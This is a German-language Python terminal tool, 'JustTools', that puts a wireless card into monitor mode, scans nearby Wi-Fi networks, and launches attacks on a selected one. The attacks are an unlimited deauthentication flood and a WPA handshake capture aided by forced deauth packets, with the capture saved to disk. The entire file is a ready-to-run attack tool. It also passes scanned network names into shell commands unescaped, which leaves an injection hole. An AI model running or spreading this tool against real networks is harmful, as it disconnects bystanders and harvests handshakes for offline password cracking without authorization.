#!/usr/bin/env python3
import curses
import os
import subprocess
import signal
import time
import re

# Interface Konfiguration (Standardmäßig wlan0)
INTERFACE = "wlan0"
MONITOR_INTERFACE = "wlan0mon"

def run_command(command):
    try:
        result = subprocess.run(command, shell=True, check=True, capture_output=True, text=True)
        return result.stdout
    except subprocess.CalledProcessError as e:
        return f"Fehler: {e.stderr}"

def enable_monitor_mode():
    run_command(f"airmon-ng start {INTERFACE}")

def disable_monitor_mode():
    run_command(f"airmon-ng stop {MONITOR_INTERFACE}")

def get_wifi_list():
    # Scannt nach WLANs mit airodump-ng (kurzer Scan)
    # In einer echten Umgebung müsste dies länger laufen
    # Hier simulieren wir den Prozess für die TUI-Struktur
    scan_file = "/tmp/scan-01.csv"
    if os.path.exists(scan_file):
        os.remove(scan_file)
    
    # Startet airodump-ng im Hintergrund für 5 Sekunden
    proc = subprocess.Popen(f"airodump-ng {MONITOR_INTERFACE} --write /tmp/scan --output-format csv", 
                            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(5)
    proc.terminate()
    
    wifis = []
    if os.path.exists(scan_file):
        with open(scan_file, 'r') as f:
            lines = f.readlines()
            for line in lines:
                parts = line.split(',')
                if len(parts) > 13 and len(parts[0]) == 17: # Einfacher Check für BSSID
                    bssid = parts[0].strip()
                    channel = parts[3].strip()
                    essid = parts[13].strip()
                    if essid:
                        wifis.append({"essid": essid, "bssid": bssid, "channel": channel})
    return wifis

def draw_menu(stdscr, selected_idx, menu_items, header_text):
    stdscr.clear()
    h, w = stdscr.getmaxyx()
    
    # Status oben rechts
    status_text = "Monitor Mode enabled"
    stdscr.addstr(0, w - len(status_text) - 1, status_text, curses.A_BOLD)
    
    # Header in der Mitte
    stdscr.addstr(1, w//2 - len("JustTools")//2, "JustTools", curses.A_BOLD | curses.A_UNDERLINE)
    stdscr.addstr(2, w//2 - len(header_text)//2, header_text)
    
    for idx, item in enumerate(menu_items):
        x = w//2 - len(item)//2
        y = 4 + idx
        if idx == selected_idx:
            stdscr.attron(curses.color_pair(1))
            stdscr.addstr(y, x, item)
            stdscr.attroff(curses.color_pair(1))
        else:
            stdscr.addstr(y, x, item)
    
    stdscr.refresh()

def wifi_selection_menu(stdscr, title):
    stdscr.clear()
    stdscr.addstr(2, 2, "Scanne nach WLANs... Bitte warten (5s)")
    stdscr.refresh()
    
    wifis = get_wifi_list()
    if not wifis:
        stdscr.addstr(4, 2, "Keine WLANs gefunden. Drücke eine Taste...")
        stdscr.getch()
        return None
    
    current_row = 0
    while True:
        stdscr.clear()
        stdscr.addstr(1, 2, title, curses.A_BOLD)
        for idx, wifi in enumerate(wifis):
            text = f"{idx+1}. {wifi['essid']} ({wifi['bssid']}) Ch: {wifi['channel']}"
            if idx == current_row:
                stdscr.attron(curses.color_pair(1))
                stdscr.addstr(3 + idx, 2, text)
                stdscr.attroff(curses.color_pair(1))
            else:
                stdscr.addstr(3 + idx, 2, text)
        
        key = stdscr.getch()
        if key == curses.KEY_UP and current_row > 0:
            current_row -= 1
        elif key == curses.KEY_DOWN and current_row < len(wifis) - 1:
            current_row += 1
        elif key == ord('\n'):
            return wifis[current_row]
        elif key == 27: # ESC
            return None

def attack_confirm(stdscr, wifi, attack_type):
    stdscr.clear()
    stdscr.addstr(2, 2, f"{attack_type} auf {wifi['essid']} starten?")
    stdscr.addstr(4, 2, "y - Starten")
    stdscr.addstr(5, 2, "n - Abbrechen / Zurück")
    stdscr.refresh()
    
    while True:
        key = stdscr.getch()
        if key == ord('y') or key == ord('Y'):
            return True
        elif key == ord('n') or key == ord('N'):
            return False

def run_deauth(stdscr, wifi):
    stdscr.clear()
    stdscr.addstr(2, 2, f"Deauther Attacke auf {wifi['essid']} läuft...")
    stdscr.addstr(4, 2, "Drücke STRG+C zum Beenden")
    stdscr.refresh()
    
    # Kanal wechseln
    run_command(f"iwconfig {MONITOR_INTERFACE} channel {wifi['channel']}")
    
    try:
        # Startet aireplay-ng
        cmd = f"aireplay-ng --deauth 0 -a {wifi['bssid']} {MONITOR_INTERFACE}"
        process = subprocess.Popen(cmd, shell=True)
        while True:
            time.sleep(1)
            if process.poll() is not None:
                break
    except KeyboardInterrupt:
        if process:
            process.terminate()
    except Exception as e:
        stdscr.addstr(6, 2, f"Fehler: {str(e)}")
        stdscr.getch()

def run_handshake(stdscr, wifi):
    stdscr.clear()
    stdscr.addstr(2, 2, f"Handshake Capture für {wifi['essid']} läuft...")
    stdscr.addstr(4, 2, "Warte auf Handshake... Drücke STRG+C zum Beenden")
    stdscr.refresh()
    
    # Kanal wechseln
    run_command(f"iwconfig {MONITOR_INTERFACE} channel {wifi['channel']}")
    
    try:
        # Startet airodump-ng um Handshake zu fangen
        cap_file = f"/home/ubuntu/handshake_{wifi['essid'].replace(' ', '_')}"
        cmd = f"airodump-ng -c {wifi['channel']} --bssid {wifi['bssid']} -w {cap_file} {MONITOR_INTERFACE}"
        process = subprocess.Popen(cmd, shell=True)
        
        # Optional: Parallel Deauth senden um Handshake zu provozieren
        deauth_proc = subprocess.Popen(f"aireplay-ng --deauth 5 -a {wifi['bssid']} {MONITOR_INTERFACE}", shell=True, stdout=subprocess.DEVNULL)
        
        while True:
            time.sleep(1)
            if process.poll() is not None:
                break
    except KeyboardInterrupt:
        if process:
            process.terminate()
    except Exception as e:
        stdscr.addstr(6, 2, f"Fehler: {str(e)}")
        stdscr.getch()

def main(stdscr):
    # Root Check
    if os.geteuid() != 0:
        print("Dieses Skript muss mit sudo gestartet werden!")
        return

    # Curses Setup
    curses.curs_set(0)
    curses.init_pair(1, curses.COLOR_BLACK, curses.COLOR_WHITE)
    
    # Monitor Mode direkt einschalten
    stdscr.clear()
    stdscr.addstr(0, 0, "Aktiviere Monitor Mode...")
    stdscr.refresh()
    enable_monitor_mode()
    
    menu_items = ["1. Deauther", "2. Handshake", "Beenden"]
    current_row = 0
    
    while True:
        draw_menu(stdscr, current_row, menu_items, "Hauptmenü")
        
        key = stdscr.getch()
        
        if key == curses.KEY_UP and current_row > 0:
            current_row -= 1
        elif key == curses.KEY_DOWN and current_row < len(menu_items) - 1:
            current_row += 1
        elif key == ord('\n'):
            if current_row == 0: # Deauther
                wifi = wifi_selection_menu(stdscr, "Deauther: WLAN Auswahl")
                if wifi and attack_confirm(stdscr, wifi, "Deauther"):
                    run_deauth(stdscr, wifi)
            elif current_row == 1: # Handshake
                wifi = wifi_selection_menu(stdscr, "Handshake: WLAN Auswahl")
                if wifi and attack_confirm(stdscr, wifi, "Handshake"):
                    run_handshake(stdscr, wifi)
            elif current_row == 2: # Beenden
                break
        
    # Cleanup
    disable_monitor_mode()

if __name__ == "__main__":
    try:
        curses.wrapper(main)
    except KeyboardInterrupt:
        # Sicherstellen, dass Monitor Mode beendet wird
        os.system(f"airmon-ng stop {MONITOR_INTERFACE} > /dev/null 2>&1")
        print("\nBeendet durch Nutzer.")
